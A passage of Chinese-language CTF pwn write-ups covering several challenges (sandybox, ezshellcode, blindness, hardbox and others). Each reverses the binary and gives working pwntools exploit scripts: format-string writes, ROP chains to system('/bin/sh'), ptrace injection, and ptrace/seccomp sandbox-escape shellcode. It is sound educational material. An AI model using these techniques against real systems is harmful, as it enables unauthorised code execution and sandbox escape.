#define PF_UNSPEC	AF_UNSPEC
#define PF_UNIX		AF_UNIX
#define PF_LOCAL	AF_LOCAL
#define PF_INET		AF_INET
#define PF_AX25		AF_AX25
#define PF_IPX		AF_IPX
#define PF_APPLETALK	AF_APPLETALK
#define	PF_NETROM	AF_NETROM
#define PF_BRIDGE	AF_BRIDGE
#define PF_ATMPVC	AF_ATMPVC
#define PF_X25		AF_X25
#define PF_INET6	AF_INET6
#define PF_ROSE		AF_ROSE
#define PF_DECnet	AF_DECnet
#define PF_NETBEUI	AF_NETBEUI
#define PF_SECURITY	AF_SECURITY
#define PF_KEY		AF_KEY
#define PF_NETLINK	AF_NETLINK
#define PF_ROUTE	AF_ROUTE
#define PF_PACKET	AF_PACKET
#define PF_ASH		AF_ASH
#define PF_ECONET	AF_ECONET
#define PF_ATMSVC	AF_ATMSVC
#define PF_RDS		AF_RDS
#define PF_SNA		AF_SNA
#define PF_IRDA		AF_IRDA
#define PF_PPPOX	AF_PPPOX
#define PF_WANPIPE	AF_WANPIPE
#define PF_LLC		AF_LLC
#define PF_IB		AF_IB
#define PF_MPLS		AF_MPLS
#define PF_CAN		AF_CAN
#define PF_TIPC		AF_TIPC
#define PF_BLUETOOTH	AF_BLUETOOTH
#define PF_IUCV		AF_IUCV
#define PF_RXRPC	AF_RXRPC
#define PF_ISDN		AF_ISDN
#define PF_PHONET	AF_PHONET
#define PF_IEEE802154	AF_IEEE802154
#define PF_CAIF		AF_CAIF
#define PF_ALG		AF_ALG
#define PF_NFC		AF_NFC
#define PF_VSOCK	AF_VSOCK
#define PF_KCM		AF_KCM
#define PF_QIPCRTR	AF_QIPCRTR
#define PF_SMC		AF_SMC
#define PF_XDP		AF_XDP
#define PF_MCTP		AF_MCTP
#define PF_MAX		AF_MAX
```

第三个参数和第一个是对应的,当然不是说这两个参数要选择完全一样的

第二个参数用于指定TCP或UDP等

```c
/**
 * enum sock_type - Socket types
 * @SOCK_STREAM: stream (connection) socket
 * @SOCK_DGRAM: datagram (conn.less) socket
 * @SOCK_RAW: raw socket
 * @SOCK_RDM: reliably-delivered message
 * @SOCK_SEQPACKET: sequential packet socket
 * @SOCK_DCCP: Datagram Congestion Control Protocol socket
 * @SOCK_PACKET: linux specific way of getting packets at the dev level.
 *		  For writing rarp and other similar things on the user level.
 *
 * When adding some new socket type please
 * grep ARCH_HAS_SOCKET_TYPE include/asm-* /socket.h, at least MIPS
 * overrides this enum for binary compat reasons.
 */
enum sock_type {
	SOCK_STREAM	= 1,
	SOCK_DGRAM	= 2,
	SOCK_RAW	= 3,
	SOCK_RDM	= 4,
	SOCK_SEQPACKET	= 5,
	SOCK_DCCP	= 6,
	SOCK_PACKET	= 10,
};
```

像这题使用的是socket(2,1,0)(不知道为什么socket(2,1,2)不行)

之后是**int __sys_connect(int fd, struct sockaddr __user *uservaddr, int addrlen)**

第一个参数是之前socket的返回`fd`

第三个一般是`0x10`

第二个

```c
struct sockaddr {
	sa_family_t	sa_family;	/* address family, AF_xxx	*/
	union {
		char sa_data_min[14];		/* Minimum 14 bytes of protocol address	*/
		DECLARE_FLEX_ARRAY(char, sa_data);
	};
};
```

这里用的是

```c
#define __SOCK_SIZE__	16		/* sizeof(struct sockaddr)	*/
struct sockaddr_in {
  __kernel_sa_family_t	sin_family;	/* Address family		*/
  __be16		sin_port;	/* Port number			*/
  struct in_addr	sin_addr;	/* Internet address		*/

  /* Pad to size of `struct sockaddr'. */
  unsigned char		__pad[__SOCK_SIZE__ - sizeof(short int) -
			sizeof(unsigned short int) - sizeof(struct in_addr)];
};
```

需要注意协议`sin_family`是小端

`sin_port`和`sin_addr`则是大端(网络字节序)

# 2022鹏城杯-one

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  char s[2056]; // [rsp+0h] [rbp-810h] BYREF
  unsigned __int64 v5; // [rsp+808h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  init(argc, argv, envp);
  memset(s, 0, 0x800uLL);
  printf("gift:%p\n", s);
  login();
  puts("Now, you can't see anything!!!");
  close(1);
  read(0, s, 0x200uLL);
  printf(s);
  return 0;
}
```

程序就是给出一个栈地址,之后关闭标准输出,并给出一个格式化字符串漏洞

主要用到printf函数会在栈上留下一些libc符号信息,例如__IO_2_1_stdout

如果修改printf的返回地址,就有可能使之保留在栈上

之后再次利用格式化字符串将stdout指向stderr,从而恢复正常的输出

# Plaid2020-sandybox

这题实现沙盒的方式有点意思,

以往pwn题实现沙盒一般都是使用seccomp或者prctl相关调用

但是这题是通过ptrace这个调用实现的

开头的sub_1330的作用主要是设置一些cpu相关

> Program does have some `rlimits` limitations, restricting the cpu usage, file sizes and numer of processes. Nothing interesting.

之后便是调用fork

**子进程**

子进程中的`prctl(1, 9LL)` 的作用是设置当前进程的核心转储行为，使之允许生成核心转储文件。

```c
if ( ptrace(PTRACE_TRACEME, 0LL, 0LL, 0LL) )
{
  v4 = __errno_location();
  v5 = strerror(*v4);
  __dprintf_chk(1LL, 1LL, "child traceme %s\n", v5);
  _exit(1);
}
```

`ptrace(PTRACE_TRACEME, 0LL, 0LL, 0LL)`使得子进程暂停并等待父进程trace

```c
v9 = getpid();
kill(v9, 19);
```

之后发送`SIGSTOP`信号(我之前一直以为kill是真kill orz)

```c
__int64 sub_D10()
{
  void (*v0)(void); // r12
  void (*v1)(void); // rbx

  syscall(37LL, 20LL);
  v0 = (void (*)(void))mmap(0LL, 0xAuLL, 7, 34, -1, 0LL);
  v1 = v0;
  __dprintf_chk(1LL, 1LL, "> ");
  do
  {
    if ( read(0, v1, 1uLL) != 1 )
      _exit(0);
    v1 = (void (*)(void))((char *)v1 + 1);
  }
  while ( v1 != (void (*)(void))((char *)v0 + 10) );
  v0();
  return 0LL;
}
```

这就是子进程的真正部分了

读入十个字节并执行,这里要注意当执行到这里时rsi刚好就是v0+10

所以完全可以读入更多shellcode

```
push 1000
pop rdx
xor eax, eax
syscall
```

**父进程**

```c
if ( waitpid(v3, &stat_loc, 0x40000000) < 0 || (_BYTE)stat_loc != 127 || BYTE1(stat_loc) != 19 )
{
  v13 = __errno_location();
  v14 = strerror(*v13);
  __dprintf_chk(1LL, 1LL, "initial waitpid fail 0x%x %s\n", (unsigned int)stat_loc, v14);
  return 1LL;
}
```

`waitpid` 函数的作用是阻塞当前进程，直到指定的子进程中的一个发生变化为止。变化可能是子进程终止、暂停、继续执行或者被恢复执行等。

stat_loc用于存储信号

```c
ptrace(PTRACE_SETOPTIONS, v12, 0LL, 0x100000LL);
```

设置跟踪进程的选项，以便跟踪进程的退出状态

```c
while ( 1 )
{
  if ( ptrace(PTRACE_SYSCALL, v12, 0LL, v15) )
  {
    v21 = *__errno_location();
    if ( v21 != 10 )
    {
      v22 = strerror(v21);
      __dprintf_chk(1LL, 1LL, "ptrace syscall1 %s\n", v22);
      goto LABEL_39;
    }
    return 0LL;
  }
  if ( waitpid(v12, &stat_loc, 0x40000000) < 0 )
    goto LABEL_34;
  if ( (_BYTE)stat_loc != 127 )
  {
    __dprintf_chk(1LL, 1LL, "so long, sucker 0x%x\n");
    return 0LL;
  }
  v15 = BYTE1(stat_loc);
  if ( BYTE1(stat_loc) == 5 )
    break;
  __dprintf_chk(2LL, 1LL, "child signal %d\n", BYTE1(stat_loc));
}
```

`PTRACE_SYSCALL` 标志表示要执行的操作是单步执行系统调用。这意味着被跟踪的进程将在**下一个**系统调用发生时停止,并等待跟踪父进程接收通知。

信号5是 SIGTRAP 信号。SIGTRAP信号是一个特殊的信号，用于调试和跟踪进程的执行。用于通知目标进程停止执行，以便调试器可以执行相关操作。

```c
if ( ptrace(PTRACE_GETREGS, v12, 0LL, v30) )
{
  v23 = __errno_location();
  v24 = strerror(*v23);
  __dprintf_chk(1LL, 1LL, "ptrace getregs %s\n", v24);
  goto LABEL_39;
}
```

得到所有的寄存器

```c
_BOOL8 __fastcall sub_DA0(unsigned int a1, struct user_regs_struct *a2)
{
  unsigned __int64 orig_ax; // rax
  unsigned __int64 di; // rdx
  __int64 v5; // r12
  __int64 v6; // rax
  __int128 v7; // [rsp+0h] [rbp-38h] BYREF
  char v8; // [rsp+10h] [rbp-28h]
  unsigned __int64 v9; // [rsp+18h] [rbp-20h]

  v9 = __readfsqword(0x28u);
  orig_ax = a2->orig_ax;
  if ( orig_ax != 8 )
  {
    if ( orig_ax > 8 )
    {
      if ( orig_ax == 37 )
        return a2->di - 1 > 0x13;
      if ( orig_ax <= 0x25 )
      {
        if ( orig_ax <= 0xB )
          return a2->si > 0x1000;
        return 1LL;
      }
      return orig_ax != 60 && orig_ax != 231 && orig_ax != 39;
    }
    if ( orig_ax == 2 )
    {
      if ( !a2->si )
      {
        di = a2->di;
        v8 = 0;
        v7 = 0LL;
        v5 = ptrace(PTRACE_PEEKDATA, a1, di, 0LL);
        v6 = ptrace(PTRACE_PEEKDATA, a1, a2->di + 8, 0LL);
        if ( v5 != -1 && v6 != -1 )
        {
          *(_QWORD *)&v7 = v5;
          *((_QWORD *)&v7 + 1) = v6;
          if ( strlen((const char *)&v7) <= 0xF
            && !strstr((const char *)&v7, "flag")
            && !strstr((const char *)&v7, "proc") )
          {
            return strstr((const char *)&v7, "sys") != 0LL;
          }
        }
      }
      return 1LL;
    }
    if ( orig_ax >= 2 && orig_ax != 3 && orig_ax != 5 )
      return 1LL;
  }
  return 0LL;
}
```

然后是一个check

`PTRACE_PEEKDATA` 标志表示进行读取进程信息,第三个参数是目标地址

这里对不少系统调用做了限制,逆向挺简单的,就不分析了

## int3绕过

且看man ptrace

> ```
>    PTRACE_SYSCALL, PTRACE_SINGLESTEP
>           Restart the stopped tracee as for PTRACE_CONT, but arrange for the tracee to be
>           stopped  at the next entry to or exit from a system call, or after execution of
>           a single instruction, respectively.   (The  tracee  will  also,  as  usual,  be
>           stopped  upon  receipt of a signal.)  From the tracer's perspective, the tracee
>           will  appear  to  have  been  stopped  by  receipt  of  a  SIGTRAP.   So,   for
>           PTRACE_SYSCALL, for example, the idea is to inspect the arguments to the system
>           call at the first stop, then do another PTRACE_SYSCALL and inspect  the  return
>           value  of  the system call at the second stop.  The data argument is treated as
>           for PTRACE_CONT.  (addr is ignored.)
> ```

可以看到ptrace(PTRACE_SYSCALL,…)**不仅会在进入syscall时停止,而且还会在退出时停止**

并且最重要的是其并无法识别此时究竟是进入syscall还是退出syscall

那么如果我们颠倒检查的顺序,那么check的就是退出时候的寄存器,而真正进入syscall时却没有检查

至于如何做到就要利用`int 3`这个软中断,`int 3`我们都知道是用于调试目的的软件中断,当触发 `int 3` 中断的时候，调试器会捕获到这个中断，误以为此时是进入syscall,然后暂停程序的执行进行检查

exp

```py
from pwn import*
p=process('./sandybox')

shellcode = asm('''
push 1000
pop rdx
xor eax, eax
syscall
nop
nop
''', arch='amd64')

p.send(shellcode)
# Invoke int3 to invert the main tracer loop
shellcode = asm('''

nop
nop
nop
nop
nop
mov rax, 8
int3
''', arch='amd64')

# And now just read the flag file :)
shellcode += asm(shellcraft.amd64.cat('flag'), arch='amd64')
#gdb.attach(p)
#pause()
p.send(shellcode)

p.interactive()
```

[CTFtime.org / PlaidCTF 2020 / sandybox / Writeup](https://ctftime.org/writeup/20115)

## ptrace

[Linux沙箱入门——ptrace从0到1-安全客 - 安全资讯平台 (anquanke.com)](https://www.anquanke.com/post/id/231078)

在Linux系统中，进程状态除了我们所熟知的`TASK_RUNNING`，`TASK_INTERRUPTIBLE`，`TASK_STOPPED`等，还有一个`TASK_TRACED`，而`TASK_TRACED`将调试程序断点成为可能。

1. **R (TASK_RUNNING)，可执行状态。**
2. **S (TASK_INTERRUPTIBLE)，可中断的睡眠状态。**
3. **D (TASK_UNINTERRUPTIBLE)，不可中断的睡眠状态。**
4. **T (TASK_STOPPED or TASK_TRACED)，暂停状态或跟踪状态。**

当使用了ptrace跟踪后，**所有发送给被跟踪的子进程的信号(除了SIGKILL)，都会被转发给父进程**，而子进程则会被阻塞，这时子进程的状态就会被系统标注为TASK_TRACED，而父进程收到信号后，就可以对停止下来的子进程进行检查和修改，然后让子进程继续运行。

```cc
#include <sys/ptrace.h>
long ptrace(enum __ptrace_request request, pid_t pid, void *addr, void *data);
```

一共有四个参数：

- `request`: 表示要执行的操作类型。反调试会用到`PT_DENY_ATTACH`，调试会用到`PTRACE_ATTACH`
- `pid`: 要操作的目标进程ID
- `addr`: 要监控的目标内存地址
- `data`: 保存读取出或者要写入的数据

request常见的可能取值有

```c
enum __ptrace_request
{
    PTRACE_TRACEME = 0,        //被调试进程调用
    PTRACE_PEEKTEXT = 1， //从内存addr处读取一个字节
    PTRACE_PEEKDATA = 2,    //查看内存addr处的一个字节
    PTRACE_PEEKUSER = 3,    //查看struct user 结构体的值
    PTRACE_POKETEXT = 4， //查看内存addr处一个字大小的内存（4字节）
    PTRACE_POKEDATA = 5,    //修改内存addr处一个字大小的内存（4字节）
    PTRACE_POKEUSER = 6,    //修改struct user结构体的值
    PTRACE_CONT = 7,        //被调试进程pid继续
    PTRACE_SINGLESTEP = 9,    //被调试进程pid执行一条汇编指令
    PTRACE_GETREGS = 12,    //获取寄存器(struct user_regs_struct)到内存data中
    PTRACE_SETREGS = 13,    //设置内存data上的数据为寄存器(struct user_regs_struct)
    PTRACE_ATTACH = 16,        //附加进程pid
    PTRACE_DETACH = 17,        //解除附加进程pid
    PTRACE_SYSCALL = 24,    //让被调试进程pid在下一次系统调用入口或出口停止
};

long int ptrace (enum __ptrace_request __request, ...)
```

`PTRACE_TRACEME`标志tracee表明自己想要被追踪，这会自动与父进程建立追踪关系，这也是唯一能被tracee使用的request，其他的request都由tracer指定。

寄存器相关结构定义如下

```c
struct user_regs_struct {
	unsigned long	r15;
	unsigned long	r14;
	unsigned long	r13;
	unsigned long	r12;
	unsigned long	bp;
	unsigned long	bx;
	unsigned long	r11;
	unsigned long	r10;
	unsigned long	r9;
	unsigned long	r8;
	unsigned long	ax;
	unsigned long	cx;
	unsigned long	dx;
	unsigned long	si;
	unsigned long	di;
	unsigned long	orig_ax;
	unsigned long	ip;
	unsigned long	cs;
	unsigned long	flags;
	unsigned long	sp;
	unsigned long	ss;
	unsigned long	fs_base;
	unsigned long	gs_base;
	unsigned long	ds;
	unsigned long	es;
	unsigned long	fs;
	unsigned long	gs;
};
```

还有配套的偏移值

```c
##/arch/x86/include/uapi/asm/ptrace-abi.h
#define R15 0
#define R14 8
#define R13 16
#define R12 24
#define RBP 32
#define RBX 40
/* These regs are callee-clobbered. Always saved on kernel entry. */
#define R11 48
#define R10 56
#define R9 64
#define R8 72
#define RAX 80
#define RCX 88
#define RDX 96
#define RSI 104
#define RDI 112
/*
 * On syscall entry, this is syscall#. On CPU exception, this is error code.
 * On hw interrupt, it's IRQ number:
 */
#define ORIG_RAX 120
/* Return frame for iretq */
#define RIP 128
#define CS 136
#define EFLAGS 144
#define RSP 152
#define SS 160
#endif /* __ASSEMBLY__ */

/* top of stack page */
#define FRAME_SIZE 168
```

更多相关request可以看man手册或者内核源码

此外现在ptrace多了一些安全机制,即/proc/sys/kernel/yama/ptrace_scope

当该值被设置为1时，只能允许非特权用户ptrace跟踪自己的子进程

即使是属于自己的进程，如果不是子进程，仍然没有权限去attach，借此来实现一定程度上的避免ptrace进程注入

# NCTF2022-ezshellcode

题目很短

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  unsigned int v3; // eax
  __int64 v5; // [rsp+8h] [rbp-8h]

  init(argc, argv, envp);
  v3 = getpid();
  printf("Pid: %d\n", v3);
  buf = mmap((void *)0x401000, 0x1000uLL, 7, 34, -1, 0LL);
  read(0, buf, 0x1000uLL);
  v5 = seccomp_init(2147418112LL);
  seccomp_rule_add(v5, 0LL, 41LL, 0LL);
  seccomp_rule_add(v5, 0LL, 49LL, 0LL);
  seccomp_rule_add(v5, 0LL, 42LL, 0LL);
  seccomp_rule_add(v5, 0LL, 50LL, 0LL);
  seccomp_load(v5);
  close(0);
  close(1);
  close(2);
  ((void (*)(void))buf)();
  return 0;
}
```

运行任意代码执行,但是关闭了0,1,2三个标准流

在ezthree这题中我们是通过socket通信来实现获取flag

但这题很贴心的去除了socket相关系统调用

不过却给了我们进程的pid,并且可以发现在Dockerfile中有这么一句

```shell
echo 0 > /proc/sys/kernel/yama/ptrace_scope
```

关闭了ptrace特权保护

那么接下来的思路就很明确了,我们打开两个ezshellcode进程

其中A进程在得到其pid后阻塞在那,暂时不管

B进程则利用A的pid去ptrace注入A进程,并在读取完shellcode后,利用ptrace使得A进程直接跳转到shellcode处执行,跳过关闭0,1,2

**exp:**

```py
from pwn import *

p=process('./pwn')
# libc=ELF('./libc.so.6')
context.log_level = 'debug'
context.arch = 'amd64'
r = lambda x: p.recv(x)
ra = lambda: p.recvall()
rl = lambda: p.recvline(keepends=True)
ru = lambda x: p.recvuntil(x, drop=True)
sl = lambda x: p.sendline(x)
sa = lambda x, y: p.sendafter(x, y)
sla = lambda x, y: p.sendlineafter(x, y)
ia = lambda: p.interactive()
c = lambda: p.close()
li = lambda x: log.info(x)
db = lambda: gdb.attach(p)

r=process('./pwn')
r.recvuntil('Pid: ')
pid=int(r.recvuntil('\n'))
info('pid->'+hex(pid))

shellcode=shellcraft.ptrace(0x10,pid,0,0)
shellcode+=shellcraft.ptrace(0x18,pid,0,0)
shellcode+=shellcraft.wait4(pid,0,0)
shellcode+=shellcraft.ptrace(12,pid,0,0x401500)
shellcode+='''
   mov r9,0x401000
   mov r8,0x401500
   mov r11,qword ptr [r8+0x78]
   mov r12,0
   cmp r11,r12
   je return
   mov qword ptr [r8+0x80],r9
'''#如果是read调用则允许,并去到下一次syscall循环
shellcode+=shellcraft.ptrace(13,pid,0x401500)+shellcraft.ptrace(17,pid,0,0)+'''
return:
    mov r13,0x401013
    jmp r13
'''

sl(asm(shellcode))
p.interactive()

r.sendline(asm(shellcraft.sh()))
r.interactive()
```

# volgactf2024-warm_of_pon

题目东西不多

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  __int64 v4; // [rsp+8h] [rbp-28h]
  char format[24]; // [rsp+10h] [rbp-20h] BYREF
  unsigned __int64 i; // [rsp+28h] [rbp-8h]
  __int64 savedregs; // [rsp+30h] [rbp+0h]
  void *retaddr; // [rsp+38h] [rbp+8h]

  setup(argc, argv, envp);
  v4 = 0LL;
  *(&savedregs - 305) = (unsigned __int64)malloc(8uLL) & 0xFFFFFFFFFFFFF000LL;
  *(_QWORD *)*(&savedregs - 305) = retaddr;
  gets(format);
  printf(format);
  for ( i = 0LL; i <= 0x20; ++i )
  {
    if ( *(_QWORD *)((i << 12) + *(&savedregs - 305)) )
      retaddr = *(void **)((i << 12) + *(&savedregs - 305));
  }
  return 0;
}
```

一开始将retaddr保存到堆中,然后有一个栈溢出一个格式化字符串漏洞

直接修改栈上的返回地址是没有用的,因为格式化字符串漏洞之后会从堆上恢复之前保存的地址

一开始的思路是劫持.fini.array

但发现其没有写权限,后来一度没有思路

直到发现最后那个循环很奇怪,最后越看越觉得是爆破

那个循环就是为了加大爆破成功的概率,因为他会检查整个堆,并且以后找到的为返回地址,这极大提高了成功的概率(大概提了二十倍)

**exp:**

```py
from pwn import *

while True:
    sh = remote('172.105.246.203', 1339)

    payload = b'%4555c%11$ln%117c%12$hhn' + p64(0x568000) + p64(0x568000 + 2)
    #0x568000是随便选的,只要在堆范围内就行
    sh.sendline(payload)

    output = sh.recvall()

    if b'CTF' in output:
        print(output)
        break

    sh.close()
```

# wm2024-blindness

允许我们申请一个任意大小的chunk

之后再解释256字节的brainfuck

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  size_t v4; // rdx
  unsigned int sizea; // [rsp+Ch] [rbp-14h]
  unsigned int size; // [rsp+Ch] [rbp-14h]
  void *size_4; // [rsp+10h] [rbp-10h]

  write(1, "Pls input the data size\n", 0x18uLL);
  sizea = readInt();
  data = (__int64)malloc(sizea);
  if ( !data )
    goto LABEL_2;
  write(1, "Pls input the code size\n", 0x18uLL);
  size = readInt();
  if ( size > 0x100 )
    return -1;
  size_4 = malloc(size);
  if ( !size_4 )
  {
LABEL_2:
    write(1, "error\n", 6uLL);
    return -1;
  }
  v4 = strlen("Pls input your code\n");
  write(1, "Pls input your code\n", v4);
  read(0, size_4, size);
  executeBrainfuck(size_4);
  return 0;
}
```

其允许我们在申请出的堆块附近任意读写,但是只能向上读写

这要如何利用?

我们知道在malloc申请时,如果现有堆无法满足分配大小,会有两种情况,一种是抬高brk拓展现有堆,还有一种是直接使用mmap分配

当申请大小较大时会是第二种情况

且可以观察到,这种情况下,这个申请出来的堆块是于libc区域相邻的,也就是出题人给的hint

```c
    0x5625ff3e2000     0x5625ff3e3000 r--p     1000 0      /home/ctf/pwn
    0x5625ff3e3000     0x5625ff3e4000 r-xp     1000 1000   /home/ctf/pwn
    0x5625ff3e4000     0x5625ff3e5000 r--p     1000 2000   /home/ctf/pwn
    0x5625ff3e5000     0x5625ff3e6000 r--p     1000 2000   /home/ctf/pwn
    0x5625ff3e6000     0x5625ff3e7000 rw-p     1000 3000   /home/ctf/pwn
    0x5625ff6b3000     0x5625ff6d4000 rw-p    21000 0      [heap]
    0x7f2a72e98000     0x7f2a72f99000 rw-p   101000 0      [anon_7f2a72e98]
    0x7f2a72f99000     0x7f2a72fbb000 r--p    22000 0      /home/ctf/lib/x86_64-linux-gnu/libc-2.31.so
    0x7f2a72fbb000     0x7f2a73133000 r-xp   178000 22000  /home/ctf/lib/x86_64-linux-gnu/libc-2.31.so
    0x7f2a73133000     0x7f2a73181000 r--p    4e000 19a000 /home/ctf/lib/x86_64-linux-gnu/libc-2.31.so
    0x7f2a73181000     0x7f2a73185000 r--p     4000 1e7000 /home/ctf/lib/x86_64-linux-gnu/libc-2.31.so
    0x7f2a73185000     0x7f2a73187000 rw-p     2000 1eb000 /home/ctf/lib/x86_64-linux-gnu/libc-2.31.so
    0x7f2a73187000     0x7f2a7318d000 rw-p     6000 0      [anon_7f2a73187]
    0x7f2a7318d000     0x7f2a7318e000 r--p     1000 0      /home/ctf/lib/x86_64-linux-gnu/ld-2.31.so
    0x7f2a7318e000     0x7f2a731b1000 r-xp    23000 1000   /home/ctf/lib/x86_64-linux-gnu/ld-2.31.so
    0x7f2a731b1000     0x7f2a731b9000 r--p     8000 24000  /home/ctf/lib/x86_64-linux-gnu/ld-2.31.so
    0x7f2a731ba000     0x7f2a731bb000 r--p     1000 2c000  /home/ctf/lib/x86_64-linux-gnu/ld-2.31.so
    0x7f2a731bb000     0x7f2a731bc000 rw-p     1000 2d000  /home/ctf/lib/x86_64-linux-gnu/ld-2.31.so
    0x7f2a731bc000     0x7f2a731bd000 rw-p     1000 0      [anon_7f2a731bc]
    0x7ffed494a000     0x7ffed496b000 rw-p    21000 0      [stack]
    0x7ffed49f3000     0x7ffed49f7000 r--p     4000 0      [vvar]
    0x7ffed49f7000     0x7ffed49f9000 r-xp     2000 0      [vdso]
0xffffffffff600000 0xffffffffff601000 --xp     1000 0      [vsyscall]
```

也就是说题目中的chunk附近任意读写可以转换为libc/ld任意读写

考虑到只有一次机会,所以显然是要在无泄漏的情况下完成利用,修改stdout等结构体是行不通的

此时一个思路就是修改link_map的fini函数,是的函数退出时执行题目给的后门

一开始想叉了,想直接修改DT_FINI_ARRAY到DT_INIT_ARRAY,然后l_addr修改为9直接进入后门

但是发现这样会使得找fini_array的时候访问段错误,因为是从9+0x3d88找

所以最后还是选择修改DT_FINI使其指向0x3d80处,然后DT_FINI_ARRAY修改为NULL,l_addr保持为9

这样最后就会直接调用后门

**exp:**

```py
# -*- coding: utf-8 -*-
import sys
import os
from pwn import *
from ctypes import *
#context.log_level = 'debug'
def write(addr,content):
    content = list(content)
    payload = "@" + p32(addr)
    for i in range(len(content)):
        payload += '.' + p8(ord(content[i]))
        payload += '>'
    return payload
def exp():
    p.recv()
    p.send(str(0x100000))
    p.recv()
    p.send(str(0x100))
    p.recv()
    payload = write(0x338180,p64(9))
    payload += write(0xa8-8,b'\x80')
    payload += write(0x67,p64(0))

    payload += 'q'
    gdb.attach(p)
    pause()
    p.send(payload)
    p.interactive()
if __name__ == "__main__":
    binary = './main'
    elf = ELF('./main')
    context.binary = binary
    if(len(sys.argv) == 3):
        p = remote(sys.argv[1],sys.argv[2])
    else:
        p = process(binary)
    exp()
```

这都是建立在存在后门的情况下,此外如果没有后门,但同样有system也是能做的

发现到执行fini函数时,rdi固定为一个指向ld上可读写的段,在此之前现在这个位置写上`/bin/sh`即可,其他的只需要l_addr修改为system@plt与.init中值的差值即可

不过对其他更普遍的题而言,没啥太大的借鉴性,毕竟都有任意写的能力了,不如用其他方法

# ez_overflow

```c
__int64 __fastcall main(__int64 a1, char **a2, char **a3)
{
  char buf[8]; // [rsp+8h] [rbp-8h] BYREF

  sub_401176(a1, a2, a3);
  puts("I hear stack overflow is pretty easy?");
  read(0, buf, 0x18uLL);
  return 0LL;
}
```

函数十分简单,开头的那个`sub_401176`用于设置缓冲区没什么好说的

之后就是一个栈溢出但只能溢出8字节

第一思路肯定是栈迁移然后再次返回到read处,事实也确实如此

不过我们一次只能写0x18字节,这其中还包括了下一次需要使用的rbp和保存地址

因此真正有效的只有8个字节

那么显然是要多次调用read每次写8个字节,一步步布置rop流

第一次尝试的时候犯了一个错误,就是如果写完8字节之后直接跳转前往布置下一个8字节,就会因为栈迁移交替使得rbp与rsp靠的太近,从而写这一次rop流时会覆盖call read时保存的返回地址,进而段错误

解决办法就是每一次写完8个字节后,就将栈抬高到别处去,然后才再次返回到布置rop处,总之就是让rsp与rbp距离远一点

就是常规的rop加了一点套路

**exp:**

```py
from pwn import*

elf_path='./ez'

libc=ELF('/home/aichch/glibc-all-in-one/libs/2.35-0ubuntu3_amd64/libc.so.6',checksec=False)

elf=ELF(elf_path,checksec=False)

context.binary=elf_path

context.log_level='debug'

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:log.success('{} = {:#x}'.format(name, addr))

def dbg(script = 0):
	if(script):
		gdb.attach(p, script)
	else:
		gdb.attach(p)
		pause()

local=1

def run():
	if(local):
		return process(elf_path)
	return remote('127.0.0.1',1234)

p=run()
pop_rdi_ret=0x0000000000401185
leave_ret=0x401208
bss1=0x404600
bss2=0x404800
main_read=0x4011ed
ret=0x4010C4

sa(b'easy?\n',b'a'*8+p64(bss1)+p64(main_read))
s(b'/bin/sh\0'+p64(bss2)+p64(main_read))#这里binsh写早了,导致之后被覆盖了,但懒得改了

s(b'a'*8+p64(bss1+0x8)+p64(main_read))
s(p64(bss2)+p64(bss2)+p64(main_read))

s(b'a'*8+p64(bss1+0x10)+p64(main_read))
s(p64(pop_rdi_ret)+p64(bss2)+p64(main_read))

s(b'a'*8+p64(bss1+0x18)+p64(main_read))
s(p64(0x403FE8)+p64(bss2)+p64(main_read))

s(b'a'*8+p64(bss1+0x20)+p64(main_read))
s(p64(elf.plt['puts'])+p64(bss2)+p64(main_read))
#dbg()
s(b'a'*8+p64(bss1+0x28)+p64(main_read))
s(p64(0x4011ED)+p64(bss1)+p64(leave_ret))

read_addr=u64(r(6).ljust(8,b'\x00'))
libc.address=read_addr-libc.sym['read']
leak('libc',libc.address)

s(b'a'*8+p64(bss2+0x58)+p64(main_read))
s(b'/bin/sh\0'+p64(bss2)+p64(main_read))

s(b'a'*8+p64(bss2+0x60)+p64(main_read))
s(p64(pop_rdi_ret)+p64(bss2)+p64(main_read))

s(b'a'*8+p64(bss2+0x68)+p64(main_read))
s(p64(bss2+0x50)+p64(bss2)+p64(main_read))

s(b'a'*8+p64(bss2+0x70)+p64(main_read))
s(p64(ret)+p64(bss2)+p64(main_read))

s(b'a'*8+p64(bss2+0x78)+p64(main_read))
s(p64(libc.sym['system'])+p64(bss2)+p64(main_read))
#dbg()
s(b'a'*8+p64(bss2+0x28)+p64(main_read))
s(p64(0x4011ED)+p64(bss2+0x50)+p64(leave_ret))
irt()
```

# 2024羊城杯-hardbox

注意到沙盒并不是return KILL而是return TRACE

**内核4.8之前**

当追踪器允许系统调用继续执行时，该系统调用不会**重新通过 `seccomp` 检查**。

即使追踪器修改了系统调用的参数，这些修改后的参数也不会再被 `seccomp` 验证。

这可能导致安全风险，因为修改后的调用可能违反 `seccomp` 的规则。

**内核4.8的改进**

当追踪器允许一个系统调用继续执行时，系统调用会重新经过 `seccomp` 的检查。

所以只需要通过fork一个进程,trace该进程,并设置追踪seccomp,并在触发seccomp时datach即可绕过seccomp

```py
NR_fork = 57
NR_ptrace = 101
NR_wait = 61
PTRACE_ATTACH = 16
PTRACE_SETOPTIONS = 0x4200
PTRACE_O_TRACESECCOMP = 0x00000080
PTRACE_CONT = 7
PTRACE_DETACH = 17
shellcode = f"""
main:
/*fork()*/
    push {NR_fork}
    pop rax
    syscall
    push rax
    pop rbx
    test rax,rax
    jz child_code

/*ptrace(PTRACE_ATTACH, pid, NULL, NULL)*/
    xor r10, r10
    xor edx, edx
    mov rsi,rbx
    mov rdi,{PTRACE_ATTACH}
    push {NR_ptrace}
    pop rax
    syscall

/* wait child  */
    xor rdi, rdi
    push {NR_wait}
    pop rax
    syscall

/* ptrace(PTRACE_SETOPTIONS, pid, NULL, PTRACE_O_TRACESECCOMP) */
    mov r10,{PTRACE_O_TRACESECCOMP}
    xor rdx, rdx
    mov rsi,rbx
    mov rdi, 0x4200
    push {NR_ptrace}
    pop rax
    syscall
    js error

/* ptrace(PTRACE_CONT, pid, NULL, NULL) */
    xor r10,r10
    xor rdx,rdx
